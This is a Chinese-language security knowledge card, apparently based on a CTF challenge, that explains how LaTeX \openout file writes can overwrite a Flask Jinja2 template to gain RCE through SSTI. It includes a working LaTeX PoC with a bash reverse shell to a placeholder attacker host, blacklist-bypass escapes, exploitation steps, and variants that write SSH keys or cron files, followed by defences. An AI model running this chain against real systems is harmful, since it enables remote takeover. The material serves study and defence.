---
id: web-generic-latex-write-template-file-ssti-rce
title: 受限 LaTeX 注入用 \newwrite/\openout 写模板文件：覆盖 Jinja2 日志模板后由日志页渲染触发 SSTI RCE
type: scenario
domain: web
path: web/generic/latex
technique: latex-newwrite-openout-template-overwrite-jinja2-ssti
tags:
- web
- latex
- file-write
- ssti
- jinja2
- flask
- rce
- openout
- template-overwrite
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1128
  verified_at: '2026-12-13T07:14:26+08:00'
  notes: 已通读原文（0图）核对：pdflatex与Flask应用目录重合、newwrite/openout写templates/log.html、write外层花括号剥离后落盘{{...}}、/log渲染触发lipsum globals os popen；IP已占位化
url: /docs/web/generic/latex/web-generic-latex-write-template-file-ssti-rce/
draft: false
kb_aliases:
- LaTeX 写文件覆盖模板
- \openout 任意文件写
- Jinja2 模板覆盖
- 日志页 SSTI
- LaTeX 到 RCE
- TeX 写文件基元
---

## 一句话结论

当 LaTeX 编译服务允许写文件时，`\newwrite` + `\openout` + `\write` 可以在编译工作目录任意创建/覆盖文件；若应用随后会用该目录里的模板渲染页面（例如 `/log` 读取日志文件并用 `templates/log.html` 渲染），把 `{{ lipsum.__globals__['os'].popen('...').read() }}` 写入模板即可在下一次访问时执行 Jinja2 表达式，拿到命令执行/反弹 shell。

## 原理

- **TeX 写文件原语**：`\newwrite\outfile` 分配写句柄，`\openout\outfile=文件名` 在当前工作目录打开/截断文件，`\write\outfile{内容}` 写入，`\closeout\outfile` 关闭。路径相对编译工作目录，`/`、`..` 等被黑名单禁止时可用 `^^2f` 转义拼出（见关联的绕过卡）。原文测试在 shell-restricted 与 shell-escape 模式下均可写，实际还受 `openout_any` 与目录权限约束。
- **写入位置与 Web 应用重合**：挑战把 `pdflatex` 起在 Flask 应用目录中，`templates/log.html` 对编译进程可写。TeX 的写操作不区分“数据文件”和“应用模板”，覆盖后应用本身就会用恶意内容去渲染。
- **Jinja2 SSTI 触发**：`/log` 路由读取 `app.log` 后 `render_template('log.html', log_contents=...)`。模板文件被替换为 `{{ lipsum.__globals__['os'].popen('bash -c "...tcp..."').read() }}`，Jinja2 在渲染时经 `lipsum` 全局函数访问 `__globals__['os']` 执行命令；响应或模板中的表达式求值即触发。
- **花括号层数**：源码写 `\write\t{{{...}}}` 时，最外层 `{}` 是 `\write` 的参数定界符、会被 TeX 剥掉，落盘内容是 `{{...}}`，正好是 Jinja2 表达式；不熟悉这一点容易写错层数。
- **为什么成立**：写文件权限与模板渲染目录重叠，且日志页把可被低权限输入影响的文件交给模板引擎解释；注入点（TeX）与执行点（Jinja2）跨组件但共享同一可写目录。

## 触发条件

- 存在 LaTeX 注入且编译进程允许 `\openout` 写文件（非 `openout_any=p` 限制、对应用目录有写权限）。
- Web 应用与 TeX 编译共享同一文件系统目录，且存在由固定模板文件渲染的路由（日志页、预览页、错误页等）。
- 模板目录对编译进程可写，或可通过相对路径/转义路径写入模板目录。
- 模板引擎未启用沙箱，允许 `__globals__`/`os` 一类属性访问。

## 利用步骤

1. 验证写文件：用 `\newwrite`+`\openout` 写一个 `test.tex`，再用 `\openin`/`\read` 读回或通过页面/日志确认落盘。
2. 定位模板：观察应用路由（如 `/log`）使用的模板文件名与相对路径，确认 TeX 工作目录到模板目录的相对路径（必要时用 `^^2f` 转义 `/`、避开被禁子串）。
3. 写入模板：`\openout` 指向 `templates/log.html`，`\write` 写入 `{{ lipsum.__globals__['os'].popen('bash -c "<reverse shell>"').read() }}`（注意 `\write` 外层的花括号会被 TeX 剥掉）。
4. 访问对应路由（如 `GET /log`）触发模板渲染，Jinja2 表达式执行命令；用 DNS/反连确认 shell。
5. 清理：恢复原模板或删除测试文件，避免影响业务（授权测试前提下）。

## PoC

```latex
\documentclass{article}
\begin{document}
\newwrite\t
\openout\t=templates^^2flog.html
\write\t{{{lipsum.__globals__['os'].popen('bash -c "^^2fbin^^2fsh -i >& ^^2fdev^^2ftcp^^2f<ATTACKER_IP>^^2f<PORT> 0>&1"').read()}}}
\closeout\t
\end{document}
```

编译该 `.tex` 后访问 `/log`（使用被覆盖模板的路由），即执行 Jinja2 表达式并反弹 shell。`^^2f` 为 `/` 的 TeX 转义；`<ATTACKER_IP>`/`<PORT>` 为占位符。

## 变体与关联

- 变体：写入位置换成 Flask/Django 的其他模板、`__init__.py`、静态资源、SSH `authorized_keys`、cron 文件等；若 Jinja2 被沙箱化，可换其他可到达的模板 gadget；无 Jinja2 时也可写 `.htaccess`/配置实现其他危害。
- 关联：关键字/路径绕过的细节见 [[web-generic-latex-blacklist-ascii-escape-string-concat-bypass]]；读文件与 `\write18` 直接执行分别见 [[web-generic-latex-input-read-arbitrary-file-read]]、[[web-generic-latex-write18-shell-escape-mpost-rce]]。
- 关联：Jinja2 SSTI gadget 的其他形态可参考 web/generic/ssti 下同类卡。
- 边界：编译在只读沙箱/容器中进行、模板目录与编译目录隔离、`openout_any=p` 限制写路径、或模板引擎沙箱开启时，该链需另找原语。

## 检测与防御

- TeX 编译放入只读、隔离的工作目录，设置 `openout_any=p`、禁用 shell escape，编译用户对应用目录无写权限。
- 模板目录只读挂载；禁止用固定模板渲染日志/用户可控文件，日志直接以纯文本输出。
- Jinja2 使用沙箱环境，禁用 `__globals__` 等属性访问；对模板文件做完整性监控。
- 审计侧：检查 LaTeX 编译工作目录与 Web 根/模板目录是否重叠，检查 `\newwrite/\openout` 是否出现在允许的语法集合中。
